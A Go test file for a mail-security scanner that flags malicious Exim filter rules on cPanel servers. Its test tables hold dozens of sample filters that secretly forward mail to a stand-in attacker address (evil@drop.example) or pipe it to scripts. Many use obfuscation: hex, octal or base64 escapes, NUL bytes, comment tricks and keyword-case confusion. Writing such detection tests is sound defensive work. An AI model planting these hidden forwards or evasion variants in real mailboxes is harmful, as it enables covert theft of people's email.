package checks

import (
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
)

// Exim (exim -bf) delivers or pipes for each of these.
func TestEximFilterHiddenDestinationsAreReported(t *testing.T) {
	mb := filterMailbox{localPart: "bob", domain: "example.com"}
	local := map[string]bool{"example.com": true}
	const (
		exfil   = "email_filter_exfil"
		pipe    = "email_filter_pipe"
		deliver = "unseen deliver evil@drop.example"
	)
	for name, tc := range map[string]struct{ script, check string }{
		"plain":            {`unseen deliver "evil@drop.example"`, exfil},
		"hex":              {`unseen deliver "evil\x40drop.example"`, exfil},
		"octal":            {`unseen deliver "evil\100drop.example"`, exfil},
		"second pass":      {`unseen deliver "evil\\x40drop.example"`, exfil},
		"literal marks":    {`unseen deliver "evil\\N@\\Ndrop.example"`, exfil},
		"bareword":         {`unseen deliver evil\x40drop.example`, exfil},
		"base64 expand":    {`unseen deliver "${base64d:ZXZpbEBkcm9wLmV4YW1wbGU=}"`, exfil},
		"operator expand":  {`unseen deliver "${tr{evil#drop.example}{#}{\\x40}}"`, exfil},
		"header expand":    {`unseen deliver "$h_x-to:"`, exfil},
		"expand and local": {`unseen deliver "$h_x-to:(@example.com"`, exfil},
		"comment before":   {`unseen deliver (c)evil@drop.example`, exfil},
		"comment after":    {`unseen deliver "evil@drop.example (@example.com"`, exfil},
		"nul escape":       {`unseen deliver "evil@drop.example\0@example.com"`, exfil},
		"nul second pass":  {`unseen deliver "evil@drop.example\\0@example.com"`, exfil},
		"nul in file":      {"unseen deliver evil@drop.example\x00@example.com", exfil},
		"joined lines":     {"unseen deliver \"ev\\ \n  il@drop.example\"", exfil},
		"vertical tab":     {"unseen\vdeliver\fevil@drop.example", exfil},
		"hash deliver":     {`if a#b is a#b then ` + deliver + ` endif`, exfil},
		"hash pipe":        {`if a#b is a#b then pipe "/home/u/x.sh" endif`, pipe},
		"quote in a word":  {`if a"b is a"b then ` + deliver + ` endif`, exfil},
		"then as text":     {`if $h_subject: is then then ` + deliver + ` endif`, exfil},
		"is as text":       {`if hi contains is then ` + deliver + ` endif`, exfil},
		"is, is as text":   {`if hi is Is then ` + deliver + ` endif`, exfil},
		"alias as text":    {`if personal alias then then ` + deliver + ` endif`, exfil},
		"if as an address": {`if foranyaddress if (a is a) then ` + deliver + ` endif`, exfil},
		"no spaces":        {`if(a is a)then ` + deliver + ` endif`, exfil},
		"if as a subject":  {`mail to bob@example.com subject if text hello ` + deliver, exfil},
		"if as a file":     {`mail expand file if return message ` + deliver, exfil},
		"if as a log line": {`testprint if ` + deliver, exfil},
		"if as a charset":  {`headers charset if ` + deliver, exfil},
		"if in a failure":  {`if a is b then fail text if endif ` + deliver, exfil},
		"if as a folder":   {`if a is a then save then else save if endif ` + deliver, exfil},
		"trusted run":      {`pipe "/usr/local/cpanel/bin/autorespond ${run{/home/u/x.sh}}"`, pipe},
		"trusted header":   {`pipe "/usr/local/cpanel/bin/autorespond $h_x-to:"`, pipe},
		"trusted escape":   {`pipe "/usr/local/cpanel/bin/autorespond \"\\x24{run{/home/u/x.sh}}\""`, pipe},
		"trusted literal":  {`pipe "/usr/local/cpanel/bin/autorespond \"\\N\\x24{run{/home/u/x.sh}}\""`, pipe},
		"local comment":    {`unseen deliver "bob@example.com (Bob)"`, exfil}, // unproven
		"name and comment": {`unseen deliver "x <evil@drop.example> (@example.com"`, exfil},
		"source route":     {`unseen deliver "@example.com,@example.com:evil@drop.example"`, exfil},
		"like a pipe":      {`unseen deliver "|/x@drop.example"`, exfil},
		"unmatched quote":  {`unseen deliver "b\"@drop.example (@example.com"`, exfil},
		"own local part":   {`unseen deliver "$local_part@drop.example"`, exfil},
		"own domain part":  {`unseen deliver "$local_part@$domain.drop.example"`, exfil},
		"local as domain":  {`unseen deliver "evil@$local_part"`, exfil},
		// Exim takes "is", "does" and "not" after an operand in any case and
		// every other keyword only in lower case.
		"Then as text":     {`if not Then is add then ` + deliver + ` endif`, exfil},
		"Then, then elif":  {`if "Then" is "add" then finish elif not Then is add then ` + deliver + ` endif`, exfil},
		"Then in brackets": {`if (THEN is THEN) then ` + deliver + ` endif`, exfil},
		"And as text":      {`if And is And or OR is or then ` + deliver + ` endif`, exfil},
		"Personal as text": {`if Personal is Personal then ` + deliver + ` endif`, exfil},
		"Delivered text":   {`if not Delivered is then then ` + deliver + ` endif`, exfil},
		"Error text":       {`if not Error_message is then and not First_delivery is then and not Manually_thawed is then then ` + deliver + ` endif`, exfil},
		"Foranyaddress":    {`if not Foranyaddress is then then ` + deliver + ` endif`, exfil},
		"Is then as text":  {`if a Is then or a IS NOT then then ` + deliver + ` endif`, exfil},
		"Does Not":         {`if a Does Not contain then then ` + deliver + ` endif`, exfil},
		"IS then as text":  {`if not a is then and not a is Contains then ` + deliver + ` endif`, exfil},
		"quoted not":       {`if "not" a is then then ` + deliver + ` endif`, exfil},
		"split in a word":  {`pipe /home/u/x(1).sh`, pipe},
	} {
		t.Run(name, func(t *testing.T) {
			got := scoreFilterRules(mustParseEximFilter(t, "# Exim filter\n"+tc.script+"\n"), mb, local, nil)
			for _, f := range got {
				if f.check == tc.check {
					return
				}
			}
			t.Fatalf("findings = %+v, want %s", got, tc.check)
		})
	}
	for name, script := range map[string]string{
		"local part":     `unseen deliver "$local_part"`,
		"own domain":     `unseen deliver "$local_part@$domain"`,
		"braces":         `unseen deliver "${lc:$local_part}@${domain}"`,
		"original":       `unseen deliver "$original_local_part@$original_domain"`,
		"original brace": `unseen deliver "${original_local_part}@${original_domain}"`,
		"lower case":     `unseen deliver "$local_part@${lc:$domain}"`,
		"domain data":    `unseen deliver "$local_part_data@$domain_data"`,
		"local suffix":   `unseen deliver "${local_part}-archive"`,
		"cPanel folder":  `deliver "\"$local_part+Junk\"@$domain"`,
		"own name":       `unseen deliver "Bob <bob@example.com>"`,
		"real comment":   "# deliver evil@drop.example\nsave \"$home/mail/x\" # pipe \"/x\"",
		"autoresponder":  `pipe "/usr/local/cpanel/bin/autorespond bob@example.com /home/u/.autorespond"`,
		"own responder":  `pipe "/usr/local/cpanel/bin/autorespond $local_part@${domain} /home/u/.autorespond"`,
		"cPanel failure": `if $h_subject: contains "deliver" then fail text "unseen deliver evil@drop.example" endif`,
		"vacation":       `if personal then mail to $reply_address subject "Re: $h_subject:" text "deliver \"evil@drop.example\"" once $home/.v endif`,
	} {
		t.Run("quiet "+name, func(t *testing.T) {
			for _, mb := range []filterMailbox{mb, {localPart: "*", domain: "example.com"}} {
				if got := scoreFilterRules(mustParseEximFilter(t, script), mb, local, nil); len(got) != 0 {
					t.Fatalf("%s: findings = %+v", mb, got)
				}
			}
		})
	}
}

// "unseen" belongs to the next command only, so this deliver keeps no copy.
func TestEximUnseenDoesNotOutliveItsCommand(t *testing.T) {
	got := scoreFilterRules(mustParseEximFilter(t, `unseen testprint "x" deliver "evil@drop.example"`), filterMailbox{localPart: "bob", domain: "example.com"}, nil, nil)
	if len(got) != 1 || got[0].retainsLocalCopy {
		t.Fatalf("findings = %+v", got)
	}
}

func TestEximFilterReadsEscapedDiscard(t *testing.T) {
	got := scoreFilterRules(mustParseEximFilter(t, `deliver "evil@drop.example" save "\x2fdev\\x2fnull"`), filterMailbox{localPart: "bob", domain: "example.com"}, nil, nil)
	if len(got) != 1 || got[0].retainsLocalCopy || !strings.Contains(got[0].reason, "discards the local copy") {
		t.Fatalf("findings = %+v", got)
	}
}

// The mailbox keeps its copy only when exim -bf ends with "Normal delivery will
// occur", delivers to the mailbox or saves into the mailbox's own folders.
func TestEximForwardKeepsCopyOnlyWhenProven(t *testing.T) {
	const deliver = "unseen deliver evil@drop.example "
	for script, want := range map[string]bool{
		deliver: true,
		deliver + `logfile /home/u/l logwrite "x"`:                           true,
		deliver + `mail to $reply_address text "away"`:                       true,
		deliver + `finish`:                                                   true,
		deliver + `unseen save /tmp/x`:                                       true,
		deliver + `unseen save /dev/null`:                                    true,
		deliver + `save "$home/mail/example.com/bob/.Archive/" 660`:          true,
		deliver + `save ${home}/mail/$domain/${local_part}/`:                 true,
		deliver + `save $home/mail/$domain/${lc:$local_part}/`:               true,
		deliver + `save $home/mail/$domain/${quote_local_part:$local_part}/`: true,
		deliver + `save /home/u/mail/example.com/bob/`:                       true,
		deliver + `deliver "\"$local_part+Archive\"@$domain"`:                true,
		deliver + `deliver Bob@Example.com`:                                  true,
		// A folder of another mailbox, or one the owner's mail program does not show.
		deliver + `save ${home}/mail/inbox`:                  false,
		deliver + `save $home/mail/example.com/other/`:       false,
		deliver + `save $home/mail/nobody.example/hidden/`:   false,
		deliver + `save $home/mail/example.com/bob/hidden/`:  false,
		deliver + `save $home/mail/example.com/bob/.Archive`: false,
		// Exim saves to BOB, to no mailbox when a value is empty, and to the alias
		// the mail came through.
		deliver + `save $home/mail/example.com/${uc:$local_part}/`:    false,
		deliver + `save $home/mail/example.com/$local_part_data/`:     false,
		deliver + `save $home/mail/$domain_data/bob/`:                 false,
		deliver + `save $home/mail/example.com/$original_local_part/`: false,
		deliver + `save $home/mail/example.com/bobby/`:                false,
		deliver + `save /home/v/mail/example.com/bob/`:                false,
		deliver + `deliver nobody@example.com`:                        false,
		deliver + `deliver "${local_part}-old@$domain"`:               false,
		deliver + `deliver "$local_part@$domain"`:                     true,
		// Exim sends these to the mailbox named $local_part, which is not there.
		deliver + `deliver \$local_part@example.com`:                                          false,
		deliver + `deliver "\\$local_part@example.com"`:                                       false,
		deliver + `deliver \N$local_part\N@example.com`:                                       false,
		deliver + `deliver "\\N$local_part\\N@example.com"`:                                   false,
		deliver + `deliver "\"$local_part\"@$domain"`:                                         true,
		`deliver evil@drop.example save "$home/mail/example.com/bob/" 660`:                    true,
		`if personal then ` + deliver + `endif if $h_subject: is b then save /dev/null endif`: true,
		// This rule never runs. CSM does not work out a condition that looks at
		// nothing in the message, and takes it as always true.
		`if personal then ` + deliver + `endif if a is b then save /dev/null endif`: false,
		deliver + `save /dev/null`:                                                   false,
		deliver + `save ${lc:/DEV/NULL}`:                                             false,
		deliver + `save "${if eq{a}{a}{/dev/null}{$home/mail/x}}"`:                   false,
		deliver + `save ${base64d:L2Rldi9udWxs}`:                                     false,
		deliver + `save /dev/../dev/null`:                                            false,
		deliver + `save //dev/null`:                                                  false,
		deliver + `save "$home/mail/../../../dev/null"`:                              false,
		deliver + `save "$home/mail/$h_x-folder:"`:                                   false,
		deliver + `save "$home/mail/\\x2e\\x2e/x"`:                                   false,
		deliver + `save "\\$home/mail/x"`:                                            false,
		deliver + `save /tmp/x`:                                                      false,
		deliver + `save $home/.x/y`:                                                  false,
		deliver + `seen finish`:                                                      false,
		deliver + `seen testprint x`:                                                 false,
		deliver + `seen mail to bob@example.com`:                                     false,
		deliver + `if a is a then seen finish endif`:                                 false,
		deliver + `deliver other@drop.example`:                                       false,
		deliver + `pipe "/usr/local/cpanel/bin/autorespond bob@example.com /home/u"`: false,
	} {
		got := scoreFilterRules(mustParseEximFilter(t, script), filterMailbox{localPart: "bob", domain: "example.com", home: "/home/u"}, map[string]bool{"example.com": true}, nil)
		if len(got) == 0 || got[0].kind != "exfil" || got[0].dest != "evil@drop.example" {
			t.Errorf("%s: findings = %+v", script, got)
			continue
		}
		if got[0].retainsLocalCopy != want || strings.Contains(got[0].reason, "keeping a local copy") != want {
			t.Errorf("%s: finding = %+v, want copy kept %v", script, got[0], want)
		}
	}
}

// The operators change these names, so the paths are not the mailbox's folder.
func TestEximOperatorOnOddMailboxNameKeepsNoCopy(t *testing.T) {
	for name, path := range map[string]string{"Bob": "${lc:$local_part}", "b,b": "${quote_local_part:$local_part}"} {
		script := "unseen deliver evil@drop.example save $home/mail/example.com/" + path + "/"
		got := scoreFilterRules(mustParseEximFilter(t, script), filterMailbox{localPart: name, domain: "example.com", home: "/home/u"}, nil, nil)
		if len(got) != 1 || got[0].retainsLocalCopy {
			t.Errorf("%s of %s: findings = %+v, want no kept copy", path, name, got)
		}
	}
}

// "*" stands for every mailbox of the domain. Exim takes it as a name.
func TestDomainFilterKeepsNoCopyInAMailboxNamedStar(t *testing.T) {
	for arg, want := range map[string]bool{
		`deliver *@example.com`:                  false,
		`deliver *+Junk@example.com`:             false,
		`save $home/mail/example.com/*/`:         false,
		`deliver $local_part@example.com`:        true,
		`deliver "\"$local_part+Junk\"@$domain"`: true,
		`save $home/mail/$domain/$local_part/`:   true,
	} {
		got := scoreFilterRules(mustParseEximFilter(t, "unseen deliver evil@drop.example "+arg), mailboxFromFilterPath("/etc/vfilters/example.com"), nil, nil)
		if len(got) != 1 || got[0].retainsLocalCopy != want {
			t.Errorf("%s: findings = %+v, want copy kept %v", arg, got, want)
		}
	}
}

// Two owners with one template do not share an address, and a listed
// expression proves nothing about where mail goes.
// It cannot be compared either, so it is never lowered for want of a campaign.
func TestUnresolvedDestinationIsNotACampaign(t *testing.T) {
	const script = `unseen deliver "$h_x-to:"`
	var all []mailFilterPending
	for _, user := range []string{"alice", "bob"} {
		mb := filterMailbox{localPart: user, domain: "example.com"}
		rules := mustParseEximFilter(t, script)
		all = append(all, mailFilterPendings("/home/u/etc/example.com/"+user+"/filter", mb, rules, nil, []string{user + "@example.com: $h_x-to:"}, false, mailFilterMechanismExim)...)
	}
	applyMailFilterCorroboration(all)
	if len(all) != 2 {
		t.Fatalf("pending = %+v", all)
	}
	for _, p := range all {
		if p.finding.Severity != alert.Critical || strings.Contains(p.finding.Details, "Cross-account") || strings.Contains(p.finding.Details, "for review") {
			t.Errorf("finding = %+v", p.finding)
		}
		if MailFilterDestination(p.finding) != "$h_x-to:" || !strings.Contains(p.finding.Message, "only known at delivery") {
			t.Errorf("finding does not name the expression: %+v", p.finding)
		}
	}
}

func TestEximEscapesCannotAddDetailLines(t *testing.T) {
	mb := filterMailbox{localPart: "bob", domain: "example.com"}
	rules := mustParseEximFilter(t, `deliver "evil@drop.example (\nDestination: x@example.net)" pipe "/x\nDestination: y"`)
	for _, p := range mailFilterPendings("/f", mb, rules, nil, nil, true, mailFilterMechanismExim) {
		if strings.Contains(p.finding.Details, "\nDestination: x@") || strings.Contains(p.finding.Details+p.finding.Message, "\nDestination: y") {
			t.Errorf("finding = %+v", p.finding)
		}
	}
}
